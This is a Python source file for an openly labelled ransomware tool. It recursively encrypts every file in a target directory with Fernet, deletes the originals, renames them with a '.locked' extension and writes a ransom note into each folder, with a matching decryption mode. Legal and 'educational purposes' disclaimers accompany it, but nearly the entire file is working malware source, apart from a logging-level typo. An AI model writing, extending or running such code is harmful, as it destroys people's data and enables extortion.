import os
import argparse
import logging
from cryptography.fernet import Fernet

logging.basicConfig(level=logging.logging.INFO, format='[%(asctime)s] %(levelname)s: %(message)s')

class Ransomware:
    def __init__(self, target_directory, key=None, extension=".locked", note_filename="HOW_TO_DECRYPT.txt", exclude_dirs=None, exclude_exts=None):
        self.target_directory = target_directory
        self.key = key if key else Fernet.generate_key()
        self.fernet = Fernet(self.key)
        self.encrypted_files = []
        self.extension = extension
        self.note_filename = note_filename
        self.exclude_dirs = [os.path.abspath(d) for d in exclude_dirs] if exclude_dirs else []
        self.exclude_exts = [ext.lower() for ext in exclude_exts] if exclude_exts else []

    def _encrypt_file(self, filepath):
        if any(filepath.startswith(ed) for ed in self.exclude_dirs) or filepath.lower().endswith(tuple(self.exclude_exts)) or filepath.endswith(self.extension) or os.path.basename(filepath) == self.note_filename:
            logging.info(f"Skipping {filepath} (excluded or already encrypted).")
            return
        try:
            with open(filepath, 'rb') as f:
                original = f.read()
            encrypted = self.fernet.encrypt(original)
            new_filepath = filepath + self.extension
            with open(new_filepath, 'wb') as f:
                f.write(encrypted)
            os.remove(filepath) # Remove original file
            self.encrypted_files.append(new_filepath)
            logging.info(f"Encrypted: {filepath} -> {new_filepath}")
        except Exception as e:
            logging.error(f"Error encrypting {filepath}: {e}")

    def _decrypt_file(self, filepath):
        if not filepath.endswith(self.extension):
            logging.info(f"Skipping {filepath} (not an encrypted file).")
            return
        try:
            with open(filepath, 'rb') as f:
                encrypted = f.read()
            decrypted = self.fernet.decrypt(encrypted)
            original_filepath = filepath[:-len(self.extension)]
            with open(original_filepath, 'wb') as f:
                f.write(decrypted)
            os.remove(filepath) # Remove encrypted file
            logging.info(f"Decrypted: {filepath} -> {original_filepath}")
        except Exception as e:
            logging.error(f"Error decrypting {filepath}: {e}")

    def _create_ransom_note(self, directory):
        note_path = os.path.join(directory, self.note_filename)
        if os.path.exists(note_path):
            return # Don't overwrite existing notes
        try:
            with open(note_path, 'w') as f:
                f.write("!!! YOUR FILES HAVE BEEN ENCRYPTED !!!\n")
                f.write("To decrypt your files, you need the decryption key.\n")
                f.write(f"Your decryption key is: {self.key.decode()}\n")
                f.write("DO NOT DELETE THIS FILE OR THE KEY!\n")
                f.write("This tool is for educational purposes only. Unauthorized use is illegal.\n")
            logging.info(f"Ransom note created in: {note_path}")
        except Exception as e:
            logging.error(f"Error creating ransom note in {directory}: {e}")

    def encrypt_target(self):
        logging.info(f"Starting encryption of {self.target_directory}")
        for root, dirs, files in os.walk(self.target_directory):
            # Create ransom note in each directory
            self._create_ransom_note(root)

            for file in files:
                filepath = os.path.join(root, file)
                self._encrypt_file(filepath)
        logging.info(f"Encryption complete. Key: {self.key.decode()}")

    def decrypt_target(self):
        logging.info(f"Starting decryption of {self.target_directory}")
        for root, _, files in os.walk(self.target_directory):
            for file in files:
                filepath = os.path.join(root, file)
                self._decrypt_file(filepath)
        logging.info("Decryption complete.")

def main():
    parser = argparse.ArgumentParser(description="Conceptual Ransomware Tool")
    parser.add_argument("action", choices=["encrypt", "decrypt"], help="Action to perform: encrypt or decrypt")
    parser.add_argument("target", help="Target directory to encrypt/decrypt")
    parser.add_argument("-k", "--key", help="Encryption key (required for decryption)")
    parser.add_argument("-e", "--extension", default=".locked", help="Extension to append to encrypted files (default: .locked)")
    parser.add_argument("-n", "--note-filename", default="HOW_TO_DECRYPT.txt", help="Filename for the ransom note (default: HOW_TO_DECRYPT.txt)")
    parser.add_argument("--exclude-dirs", nargs='*', help="Directories to exclude from encryption (space-separated list)")
    parser.add_argument("--exclude-exts", nargs='*', help="File extensions to exclude from encryption (space-separated list, e.g., .exe .dll)")

    args = parser.parse_args()

    if args.action == "decrypt" and not args.key:
        logging.error("Decryption requires a key. Please provide it with -k or --key.")
        return

    if not os.path.isdir(args.target):
        logging.error(f"Target directory does not exist: {args.target}")
        return

    if args.action == "encrypt":
        ransomware = Ransomware(args.target, extension=args.extension, note_filename=args.note_filename, exclude_dirs=args.exclude_dirs, exclude_exts=args.exclude_exts)
        ransomware.encrypt_target()
    elif args.action == "decrypt":
        try:
            key = args.key.encode() # Key must be bytes
            ransomware = Ransomware(args.target, key=key, extension=args.extension, note_filename=args.note_filename)
            ransomware.decrypt_target()
        except Exception as e:
            logging.error(f"Invalid key or decryption error: {e}")

if __name__ == "__main__":
    print("\n[LEGAL DISCLAIMER]\nThis tool is for educational and ethical testing purposes only. Unauthorized use of this tool against any system or network is illegal and strictly prohibited. The developer is not responsible for any misuse or damage caused by this software.\n")
    main()
